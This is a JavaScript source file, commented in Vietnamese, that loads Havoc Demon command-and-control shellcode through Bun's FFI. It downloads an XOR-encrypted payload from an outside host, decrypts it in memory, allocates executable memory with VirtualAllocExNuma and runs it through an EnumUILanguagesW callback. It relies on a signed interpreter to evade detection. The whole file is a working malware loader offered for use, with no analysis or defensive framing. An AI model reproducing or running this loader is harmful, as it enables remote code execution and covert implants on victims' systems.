// bun_loader.js — BYOSI: Bun (bun:ffi) nạp Havoc Demon shellcode vào bộ nhớ
// Chạy: bun.exe run bun_loader.js   (Bun chính thức, Authenticode: Codeblog CORP)
// Shellcode được XOR (key "S7K3y-2026") trước khi phục vụ; loader giải mã trong bộ nhớ.
import { dlopen, FFIType, ptr } from "bun:ffi";

const SHELLCODE_URL = process.argv[2] || "http://192.168.100.1:8080/demon.x64.bin.xor";
const XOR_KEY = new TextEncoder().encode("S7K3y-2026");
const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_EXECUTE_READWRITE = 0x40;

const res = await fetch(SHELLCODE_URL);
if (!res.ok) {
  console.error("fetch shellcode failed", res.status);
  process.exit(1);
}
const shellcode = new Uint8Array(await res.arrayBuffer());
for (let i = 0; i < shellcode.length; i++) {
  shellcode[i] ^= XOR_KEY[i % XOR_KEY.length];
}

const kernel32 = dlopen("kernel32.dll", {
  GetCurrentProcess: { args: [], returns: FFIType.ptr },
  VirtualAllocExNuma: {
    args: [FFIType.ptr, FFIType.ptr, FFIType.u32, FFIType.u32, FFIType.u32, FFIType.u32],
    returns: FFIType.ptr,
  },
  EnumUILanguagesW: { args: [FFIType.ptr, FFIType.u32, FFIType.u32], returns: FFIType.bool },
});

const msvcrt = dlopen("msvcrt.dll", {
  memcpy: { args: [FFIType.ptr, FFIType.ptr, FFIType.u32], returns: FFIType.ptr },
});

const hProc = kernel32.symbols.GetCurrentProcess();
const exec = kernel32.symbols.VirtualAllocExNuma(
  hProc, 0, shellcode.byteLength, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE, 0
);
if (!exec) {
  console.error("VirtualAllocExNuma failed");
  process.exit(1);
}
msvcrt.symbols.memcpy(exec, ptr(shellcode), shellcode.byteLength);
shellcode.fill(0); // xoá plaintext khỏi heap JS; chỉ còn trong vùng exec
kernel32.symbols.EnumUILanguagesW(exec, 0, 0);
setInterval(() => {}, 1 << 30);
